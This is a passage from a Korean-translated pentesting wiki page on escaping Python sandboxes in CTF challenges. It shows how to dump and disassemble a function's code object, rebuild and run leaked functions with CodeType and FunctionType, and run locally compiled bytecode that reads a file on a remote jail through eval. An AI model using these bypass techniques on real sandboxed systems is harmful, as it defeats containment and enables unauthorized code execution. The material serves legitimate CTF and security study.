get_flag.__code__.co_varnames
('some_input', 'var1', 'var2', 'var3')

#co_cellvars: Nonlocal variables These are the local variables of a function accessed by its inner functions.
get_flag.__code__.co_cellvars
()

#co_freevars: Free variables are the local variables of an outer function which are accessed by its inner function.
get_flag.__code__.co_freevars
()

#Get bytecode
get_flag.__code__.co_code
'd\x01\x00}\x01\x00d\x02\x00}\x02\x00d\x03\x00d\x04\x00g\x02\x00}\x03\x00|\x00\x00|\x02\x00k\x02\x00r(\x00d\x05\x00Sd\x06\x00Sd\x00\x00S'
```

### <span class="translation-source-anchor" id="disassembly-a-function"></span>**함수 역어셈블하기**

```python
import dis
dis.dis(get_flag)
  2           0 LOAD_CONST               1 (1)
              3 STORE_FAST               1 (var1)

  3           6 LOAD_CONST               2 ('secretcode')
              9 STORE_FAST               2 (var2)

  4          12 LOAD_CONST               3 ('some')
             15 LOAD_CONST               4 ('array')
             18 BUILD_LIST               2
             21 STORE_FAST               3 (var3)

  5          24 LOAD_FAST                0 (some_input)
             27 LOAD_FAST                2 (var2)
             30 COMPARE_OP               2 (==)
             33 POP_JUMP_IF_FALSE       40

  6          36 LOAD_CONST               5 ('THIS-IS-THE-FLAG!')
             39 RETURN_VALUE

  8     >>   40 LOAD_CONST               6 ('Nope')
             43 RETURN_VALUE
             44 LOAD_CONST               0 (None)
             47 RETURN_VALUE
```

**파이썬 샌드박스에서 `dis`를 가져올 수 없더라도** 함수의 **바이트코드** (`get_flag.func_code.co_code`)를 얻어 로컬에서 **역어셈블**할 수 있다는 점에 유의하세요. 불러오는 변수의 내용(`LOAD_CONST`)은 표시되지 않지만, `get_flag.func_code.co_consts`에서 내용을 추측할 수 있습니다. `LOAD_CONST`는 불러오는 변수의 오프셋도 알려주기 때문입니다.

```python
dis.dis('d\x01\x00}\x01\x00d\x02\x00}\x02\x00d\x03\x00d\x04\x00g\x02\x00}\x03\x00|\x00\x00|\x02\x00k\x02\x00r(\x00d\x05\x00Sd\x06\x00Sd\x00\x00S')
          0 LOAD_CONST          1 (1)
          3 STORE_FAST          1 (1)
          6 LOAD_CONST          2 (2)
          9 STORE_FAST          2 (2)
         12 LOAD_CONST          3 (3)
         15 LOAD_CONST          4 (4)
         18 BUILD_LIST          2
         21 STORE_FAST          3 (3)
         24 LOAD_FAST           0 (0)
         27 LOAD_FAST           2 (2)
         30 COMPARE_OP          2 (==)
         33 POP_JUMP_IF_FALSE    40
         36 LOAD_CONST          5 (5)
         39 RETURN_VALUE
    >>   40 LOAD_CONST          6 (6)
         43 RETURN_VALUE
         44 LOAD_CONST          0 (0)
         47 RETURN_VALUE
```

## <span class="translation-source-anchor" id="compiling-python"></span>파이썬 컴파일하기

이제 어떤 방법으로든 **실행할 수 없는 함수에 관한 정보를 덤프할 수 있지만** , 그 함수를 **실행**해야 한다고 **가정해 봅시다** .\
다음 예시처럼 해당 함수의 **코드 객체에 접근할 수는** 있지만, 역어셈블 결과만 읽어서는 **플래그를 계산하는 방법을 알 수 없습니다** (더 복잡한 _`calc_flag` 함수를 떠올려 보세요_).<sup>[[3]](#references)</sup>

```python
def get_flag(some_input):
    var1=1
    var2="secretcode"
    var3=["some","array"]
    def calc_flag(flag_rot2):
        return ''.join(chr(ord(c)-2) for c in flag_rot2)
    if some_input == var2:
        return calc_flag("VjkuKuVjgHnci")
    else:
        return "Nope"
```

### <span class="translation-source-anchor" id="creating-the-code-object"></span>코드 객체 만들기

먼저, 유출된 함수를 실행할 코드 객체를 만들 수 있도록 **코드 객체를 생성하고 실행하는 방법**을 알아야 합니다:

```python
code_type = type((lambda: None).__code__)
# Check the following hint if you get an error in calling this
code_obj = code_type(co_argcount, co_kwonlyargcount,
               co_nlocals, co_stacksize, co_flags,
               co_code, co_consts, co_names,
               co_varnames, co_filename, co_name,
               co_firstlineno, co_lnotab, freevars=None,
               cellvars=None)

# Execution
eval(code_obj) #Execute as a whole script

# If you have the code of a function, execute it
mydict = {}
mydict['__builtins__'] = __builtins__
function_type(code_obj, mydict, None, None, None)("secretcode")
```

> [!TIP]
> 파이썬 버전에 따라 `code_type`의 **매개변수** 순서가 **다를 수** 있습니다. 사용 중인 파이썬 버전에서 매개변수 순서를 확인하는 가장 좋은 방법은 다음을 실행하는 것입니다:
>
> ```
> import types
> types.CodeType.__doc__
> 'code(argcount, posonlyargcount, kwonlyargcount, nlocals, stacksize,\n      flags, codestring, constants, names, varnames, filename, name,\n      firstlineno, lnotab[, freevars[, cellvars]])\n\nCreate a code object.  Not for the faint of heart.'
> ```

### <span class="translation-source-anchor" id="recreating-a-leaked-function"></span>유출된 함수 재구성하기

> [!WARNING]
> 다음 예시에서는 함수 코드 객체에서 함수를 재구성하는 데 필요한 데이터를 모두 직접 가져옵니다. **실제 사례**에서는 함수를 실행하는 데 필요한 모든 **값** , 즉 **유출해야 할 값**이 **`code_type`** 입니다.

```python
fc = get_flag.__code__
# In a real situation the values like fc.co_argcount are the ones you need to leak
code_obj = code_type(fc.co_argcount, fc.co_kwonlyargcount, fc.co_nlocals, fc.co_stacksize, fc.co_flags, fc.co_code, fc.co_consts, fc.co_names, fc.co_varnames, fc.co_filename, fc.co_name, fc.co_firstlineno, fc.co_lnotab, cellvars=fc.co_cellvars, freevars=fc.co_freevars)

mydict = {}
mydict['__builtins__'] = __builtins__
function_type(code_obj, mydict, None, None, None)("secretcode")
#ThisIsTheFlag
```

### <span class="translation-source-anchor" id="bypass-defenses"></span>방어 우회

이 게시물의 앞부분에 나온 예시에서 **`compile` 함수를 사용해 어떤 파이썬 코드든 실행하는 방법**을 볼 수 있습니다. 흥미로운 점은 반복문 등 모든 것을 포함한 **한 줄 코드**로 **전체 스크립트를 실행**할 수 있다는 것입니다(**`exec`** 를 사용해도 같은 작업을 할 수 있습니다).\
어쨌든, 로컬 머신에서 **컴파일된 객체**를 **CTF 머신**에서 실행하도록 **만드는** 것이 유용할 때도 있습니다(예를 들어 CTF 환경에 `compiled` 함수가 없기 때문입니다).

예를 들어, _./poc.py_ 를 읽는 함수를 직접 컴파일하고 실행해 보겠습니다:

```python
#Locally
def read():
    return open("./poc.py",'r').read()

read.__code__.co_code
't\x00\x00d\x01\x00d\x02\x00\x83\x02\x00j\x01\x00\x83\x00\x00S'
```

```python
#On Remote
function_type = type(lambda: None)
code_type = type((lambda: None).__code__) #Get <type 'type'>
consts = (None, "./poc.py", 'r')
bytecode = 't\x00\x00d\x01\x00d\x02\x00\x83\x02\x00j\x01\x00\x83\x00\x00S'
names = ('open','read')

# And execute it using eval/exec
eval(code_type(0, 0, 3, 64, bytecode, consts, names, (), 'noname', '<module>', 1, '', (), ()))

#You could also execute it directly
mydict = {}
mydict['__builtins__'] = __builtins__
codeobj = code_type(0, 0, 3, 64, bytecode, consts, names, (), 'noname', '<module>', 1, '', (), ())
function_type(codeobj, mydict, None, None, None)()
```

`eval`이나 `exec`에 접근할 수 없다면 **적절한 함수**를 만들 수 있지만, 이를 직접 호출하면 보통 _제한 모드에서는 생성자에 접근할 수 없습니다_ 라는 오류가 발생합니다. 따라서 **제한된 환경에 없는 함수를 통해 이 함수를 호출해야 합니다.**

```python
#Compile a regular print
ftype = type(lambda: None)
ctype = type((lambda: None).func_code)
f = ftype(ctype(1, 1, 1, 67, '|\x00\x00GHd\x00\x00S', (None,), (), ('s',), 'stdin', 'f', 1, ''), {})
f(42)
```

## <span class="translation-source-anchor" id="decompiling-compiled-python"></span>컴파일된 파이썬 코드 디컴파일하기

[**https://www.decompiler.com/**](https://www.decompiler.com) 같은 도구를 사용하면 주어진 컴파일된 파이썬 코드를 **디컴파일**할 수 있습니다.

**이 튜토리얼을 확인해 보세요**:


{{#ref}}
../../basic-forensic-methodology/specific-software-file-type-tricks/.pyc.md
{{#endref}}

## <span class="translation-source-anchor" id="misc-python"></span>기타 파이썬 주제

### <span class="translation-source-anchor" id="assert"></span>어설션

`-O` 매개변수로 최적화 모드에서 실행되는 파이썬은 어설션 문과 **debug** 값에 따라 실행되는 모든 코드를 제거합니다.\
따라서 다음과 같은 검사는:<sup>[[6]](#references)</sup>

```python
def check_permission(super_user):
    try:
        assert(super_user)
        print("\nYou are a super user\n")
    except AssertionError:
        print(f"\nNot a Super User!!!\n")
```

우회됩니다

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [파이제일](https://lbarman.ch/blog/pyjail/)
- [2] [파이썬 샌드박스 탈출 - CTF 위키](https://ctf-wiki.github.io/ctf-wiki/pwn/linux/sandbox/python-sandbox-escape/)
- [3] [파이썬 샌드박스 탈출 (NdH 2013 예선 대회 풀이)](https://blog.delroth.net/2013/03/escaping-a-python-sandbox-ndh-2013-quals-writeup/)
- [4] [파이썬 '샌드박스' 탈출](https://gynvael.coldwind.pl/n/python_sandbox_escape)
- [5] [eval은 정말 위험하다](https://nedbatchelder.com/blog/201206/eval_really_is_dangerous.html)
- [6] [어설션 때문에 해킹당할 수 있는 이유](https://infosecwriteups.com/how-assertions-can-get-you-hacked-da22c84fb8f6)
- [7] [CVE-2023-33733 (ReportLab rl_safe_eval 표현식 평가 RCE) – NVD](https://nvd.nist.gov/vuln/detail/cve-2023-33733)
- [8] [c53elyas/CVE-2023-33733 PoC 및 분석 글](https://github.com/c53elyas/CVE-2023-33733)
- [9] [0xdf: University (HTB) – xhtml2pdf/ReportLab CVE-2023-33733 악용으로 RCE 획득](https://0xdf.gitlab.io/2025/08/09/htb-university.html)
- [10] [0xdf: HTB Interpreter – Mirth Connect XStream RCE, Mirth 해시 크래킹, Flask f-string eval 권한 상승](https://0xdf.gitlab.io/2026/05/30/htb-interpreter.html)
- [11] [SECCON CTF 2022 예선: 출제자 풀이 (영어)](https://blog.arkark.dev/2022/11/18/seccon-en/#misc-latexipy)
- [12] [LLM 원격 코드 실행(RCE)의 구조 분석 - CyberArk 위협 연구 블로그](https://www.cyberark.com/resources/threat-research-blog/anatomy-of-an-llm-rce)
- [13] [BuckeyeCTF 2024 출제자 풀이](https://corgi.rip/posts/buckeye-writeups/)
- [14] [GeeksforGeeks – Python의 str.format() 취약점](https://www.geeksforgeeks.org/vulnerability-in-str-format-in-python/)
- [15] [ur4ndom – GCTF 2022 트리박스](https://ur4ndom.dev/posts/2022-07-04-gctf-treebox/)
- [16] [checkoway.net - 단상 - Pickle](https://checkoway.net/musings/pickle)
- [17] [AWS MCP Python 샌드박스 무너뜨리기](https://xplo1t-sec.github.io/posts/breaking-the-aws-mcp-python-sandbox/)
- [18] [PEP 634 - 구조적 패턴 매칭: 사양](https://peps.python.org/pep-0634/#class-patterns)
- [19] [Python 문서 - 내장 함수: `eval()` 및 `str()`](https://docs.python.org/3/library/functions.html)

{{#include ../../../banners/hacktricks-training.md}}
